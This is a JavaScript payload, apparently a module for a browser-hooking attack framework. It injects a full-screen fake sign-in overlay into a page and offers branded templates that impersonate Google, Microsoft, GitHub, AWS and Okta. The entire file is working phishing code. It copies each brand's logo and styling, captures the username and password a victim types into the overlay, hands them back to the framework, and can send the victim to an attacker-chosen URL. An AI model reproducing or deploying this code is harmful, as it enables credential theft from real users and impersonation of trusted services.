// Inject phishing login overlay with branded templates
(async function(args, report) {
  var _isSVG = document.documentElement && document.documentElement.nodeName.toLowerCase() === 'svg';
  var _root = document.body || document.documentElement;
  function _el(t) { try { return document.createElementNS('http://www.w3.org/1999/xhtml', t); } catch(e) { return document.createElement(t); } }
  function _inject(el) {
    if (_isSVG) {
      var fo = document.createElementNS('http://www.w3.org/2000/svg', 'foreignObject');
      fo.setAttribute('width', '100%'); fo.setAttribute('height', '100%');
      fo.setAttribute('x', '0'); fo.setAttribute('y', '0');
      fo.setAttribute('style', 'position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:2147483647');
      fo.appendChild(el);
      _root.appendChild(fo);
      return fo;
    }
    _root.appendChild(el);
    return el;
  }

  var template = (args && args.template) || 'generic';
  var redirectUrl = (args && args.redirect_url) || '';

  if (redirectUrl) {
    var originUrl = window.location.href;
    var mode = (args && args.mode) || 'newtab';
    if (mode === 'redirect') {
      window.location.href = redirectUrl;
    } else {
      window.open(redirectUrl, '_blank');
    }
    return {
      action: mode === 'redirect' ? 'redirect' : 'newtab',
      redirect_url: redirectUrl,
      original_url: originUrl,
      template: template,
      note: mode === 'redirect' ? 'hook will die on navigation' : 'opened in new tab, hook alive',
      timestamp: Date.now()
    };
  }

  var styles = {
    generic: {
      bg: '#f5f5f5',
      accent: '#1a73e8',
      title: 'Session Expired',
      subtitle: 'Please sign in again to continue',
      logo: '',
      btnText: 'Sign In',
      fontFamily: '-apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif'
    },
    google: {
      bg: '#fff',
      accent: '#1a73e8',
      title: 'Sign in',
      subtitle: 'Use your Google Account',
      logo: '<svg viewBox="0 0 75 24" width="75" height="24" xmlns="http://www.w3.org/2000/svg" style="margin-bottom:12px">'
        + '<text x="0" y="19" font-family="Product Sans,Arial,sans-serif" font-size="22" font-weight="500">'
        + '<tspan fill="#4285F4">G</tspan><tspan fill="#EA4335">o</tspan><tspan fill="#FBBC05">o</tspan>'
        + '<tspan fill="#4285F4">g</tspan><tspan fill="#34A853">l</tspan><tspan fill="#EA4335">e</tspan></text></svg>',
      btnText: 'Next',
      fontFamily: '"Google Sans", Roboto, Arial, sans-serif'
    },
    microsoft: {
      bg: '#fff',
      accent: '#0067b8',
      title: 'Sign in',
      subtitle: '',
      logo: '<svg viewBox="0 0 120 26" width="120" height="26" xmlns="http://www.w3.org/2000/svg" style="margin-bottom:16px">'
        + '<rect x="0" y="1" width="10" height="10" fill="#f25022"/>'
        + '<rect x="12" y="1" width="10" height="10" fill="#7fba00"/>'
        + '<rect x="0" y="13" width="10" height="10" fill="#00a4ef"/>'
        + '<rect x="12" y="13" width="10" height="10" fill="#ffb900"/>'
        + '<text x="28" y="18" font-family="Segoe UI,sans-serif" font-size="15" fill="#737373">Microsoft</text></svg>',
      btnText: 'Sign in',
      fontFamily: '"Segoe UI", Tahoma, Geneva, Verdana, sans-serif',
      fieldStyle: 'border-top:none;border-left:none;border-right:none;border-bottom:2px solid #ccc;border-radius:0;padding:8px 0',
      emailFirst: true
    },
    github: {
      bg: '#0d1117',
      accent: '#238636',
      title: 'Sign in to GitHub',
      subtitle: '',
      logo: '<svg viewBox="0 0 16 16" width="48" height="48" xmlns="http://www.w3.org/2000/svg" style="margin-bottom:12px;fill:#fff">'
        + '<path d="M8 0C3.58 0 0 3.58 0 8c0 3.54 2.29 6.53 5.47 7.59.4.07.55-.17.55-.38 0-.19-.01-.82-.01-1.49-2.01.37-2.53-.49-2.69-.94-.09-.23-.48-.94-.82-1.13-.28-.15-.68-.52-.01-.53.63-.01 1.08.58 1.23.82.72 1.21 1.87.87 2.33.66.07-.52.28-.87.51-1.07-1.78-.2-3.64-.89-3.64-3.95 0-.87.31-1.59.82-2.15-.08-.2-.36-1.02.08-2.12 0 0 .67-.21 2.2.82.64-.18 1.32-.27 2-.27.68 0 1.36.09 2 .27 1.53-1.04 2.2-.82 2.2-.82.44 1.1.16 1.92.08 2.12.51.56.82 1.27.82 2.15 0 3.07-1.87 3.75-3.65 3.95.29.25.54.73.54 1.48 0 1.07-.01 1.93-.01 2.2 0 .21.15.46.55.38A8.013 8.013 0 0016 8c0-4.42-3.58-8-8-8z"/></svg>',
      btnText: 'Sign in',
      fontFamily: '-apple-system, BlinkMacSystemFont, "Segoe UI", Helvetica, Arial, sans-serif',
      labelColor: '#f0f6fc',
      inputBg: '#161b22',
      inputBorder: '#30363d',
      inputColor: '#c9d1d9',
      cardBg: '#161b22',
      cardBorder: '1px solid #30363d'
    },
    aws: {
      bg: '#f2f3f3',
      accent: '#ff9900',
      title: 'Sign in',
      subtitle: '',
      logo: '<svg viewBox="0 0 100 30" width="100" height="30" xmlns="http://www.w3.org/2000/svg" style="margin-bottom:12px">'
        + '<text x="0" y="22" font-family="Amazon Ember,Arial,sans-serif" font-size="20" font-weight="700" fill="#232f3e">aws</text>'
        + '<text x="40" y="22" font-family="Amazon Ember,Arial,sans-serif" font-size="12" fill="#232f3e"> Console</text></svg>',
      btnText: 'Sign in',
      fontFamily: '"Amazon Ember", Arial, sans-serif'
    },
    okta: {
      bg: '#f4f4f4',
      accent: '#007dc1',
      title: 'Sign In',
      subtitle: '',
      logo: '<svg viewBox="0 0 60 24" width="60" height="24" xmlns="http://www.w3.org/2000/svg" style="margin-bottom:16px">'
        + '<text x="0" y="19" font-family="Arial,sans-serif" font-size="22" font-weight="700" fill="#00297a">okta</text></svg>',
      btnText: 'Sign In',
      fontFamily: 'proxima-nova, Arial, Helvetica, sans-serif'
    }
  };

  var s = styles[template] || styles.generic;

  var phishTimeout = (args && args.timeout) || 120000;

  return new Promise(function(resolve) {
    var wrapper = null;
    var resolved = false;

    function cleanup() {
      if (wrapper) try { wrapper.parentNode.removeChild(wrapper); } catch(e) {}
      wrapper = null;
    }

    function finish(result) {
      if (resolved) return;
      resolved = true;
      cleanup();
      resolve(result);
    }

    report.onCleanup(cleanup);

    try {
      var overlay = _el('div');
      overlay.id = '__dom_phish_' + Date.now();
      overlay.style.cssText = 'position:fixed;top:0;left:0;width:100%;height:100%;background:rgba(0,0,0,0.5);z-index:2147483647;display:flex;align-items:center;justify-content:center;backdrop-filter:blur(3px)';

      var card = _el('div');
      var cardBg = s.cardBg || s.bg;
      var cardBorder = s.cardBorder ? ';border:' + s.cardBorder : '';
      card.style.cssText = 'background:' + cardBg + ';border-radius:8px;padding:40px 36px;width:360px;max-width:90vw;box-shadow:0 2px 10px rgba(0,0,0,0.3);text-align:center;font-family:' + s.fontFamily + cardBorder;

      var titleColor = s.labelColor || '#202124';
      var subtitleColor = s.labelColor ? 'rgba(255,255,255,0.7)' : '#5f6368';
      var fieldBorder = s.inputBorder || '#dadce0';
      var fieldBg = s.inputBg || '#fff';
      var fieldColor = s.inputColor || '#202124';
      var fieldCss = s.fieldStyle || 'border:1px solid ' + fieldBorder + ';border-radius:4px';
      var baseCss = 'display:block;width:100%;padding:12px 14px;font-size:15px;box-sizing:border-box;outline:none;font-family:inherit;background:' + fieldBg + ';color:' + fieldColor + ';';

      var logoHtml = s.logo || '';
      var titleHtml = s.title ? '<h2 style="margin:12px 0 6px;font-size:22px;font-weight:500;color:' + titleColor + '">' + s.title + '</h2>' : '';
      var subtitleHtml = s.subtitle ? '<p style="margin:0 0 24px;font-size:14px;color:' + subtitleColor + '">' + s.subtitle + '</p>' : '';

      var formParts = [];
      formParts.push('<form id="__dom_phish_form" autocomplete="on">');
      if (subtitleHtml) formParts.push(subtitleHtml);
      if (!s.subtitle && !s.emailFirst) formParts.push('<div style="height:16px"></div>');

      if (s.emailFirst) {
        formParts.push('<div style="text-align:left;margin-bottom:20px">');
        formParts.push('<input type="text" name="username" placeholder="Email, phone, or Skype" autocomplete="username" style="' + baseCss + fieldCss + ';margin:0"/>');
        formParts.push('</div>');
        formParts.push('<div style="text-align:left;margin-bottom:20px">');
        formParts.push('<input type="password" name="password" placeholder="Password" autocomplete="current-password" style="' + baseCss + fieldCss + ';margin:0"/>');
        formParts.push('</div>');
      } else {
        formParts.push('<input type="text" name="username" placeholder="Email or username" autocomplete="username" style="' + baseCss + fieldCss + ';margin:0 0 14px"/>');
        formParts.push('<input type="password" name="password" placeholder="Password" autocomplete="current-password" style="' + baseCss + fieldCss + ';margin:0 0 20px"/>');
      }

      formParts.push('<button type="submit" style="width:100%;padding:10px 24px;background:' + s.accent + ';color:#fff;border:none;border-radius:4px;font-size:15px;font-weight:500;cursor:pointer;font-family:inherit">' + s.btnText + '</button>');
      formParts.push('</form>');

      var fullHtml = logoHtml + titleHtml + formParts.join('');

      if (_isSVG) {
        var dp = new DOMParser();
        var xhtml = '<div xmlns="http://www.w3.org/1999/xhtml">' + fullHtml + '</div>';
        var parsed = dp.parseFromString(xhtml, 'application/xhtml+xml');
        var err = parsed.querySelector('parsererror');
        if (err) {
          xhtml = fullHtml.replace(/<br>/g, '<br/>').replace(/<input ([^>]*[^/])>/g, '<input $1/>').replace(/<img ([^>]*[^/])>/g, '<img $1/>');
          xhtml = '<div xmlns="http://www.w3.org/1999/xhtml">' + xhtml + '</div>';
          parsed = dp.parseFromString(xhtml, 'application/xhtml+xml');
          err = parsed.querySelector('parsererror');
        }
        if (!err) {
          var imported = document.importNode(parsed.documentElement, true);
          while (imported.firstChild) card.appendChild(imported.firstChild);
        } else {
          card.textContent = s.title || 'Sign in';
        }
      } else {
        card.innerHTML = fullHtml;
      }

      overlay.appendChild(card);
      wrapper = _inject(overlay);

      var form = overlay.querySelector('#__dom_phish_form') || card.querySelector('form') || document.getElementById('__dom_phish_form');
      if (!form) {
        finish({ error: 'form not found after inject', template: template, url: window.location.href, timestamp: Date.now() });
        return;
      }

      report.listen(form, 'submit', function(e) {
        e.preventDefault();
        e.stopPropagation();
        try {
          var username = form.querySelector('[name="username"]').value;
          var password = form.querySelector('[name="password"]').value;
          finish({
            captured: { username: username, password: password },
            template: template,
            url: window.location.href,
            timestamp: Date.now()
          });
        } catch(ex) {
          finish({ error: ex.message, template: template, url: window.location.href, timestamp: Date.now() });
        }
      });

      report.setTimeout(function() {
        finish({ error: 'timeout', template: template, url: window.location.href, timestamp: Date.now() });
      }, phishTimeout);
    } catch(e) {
      finish({ error: e.message, template: template, url: window.location.href, timestamp: Date.now() });
    }
  });
})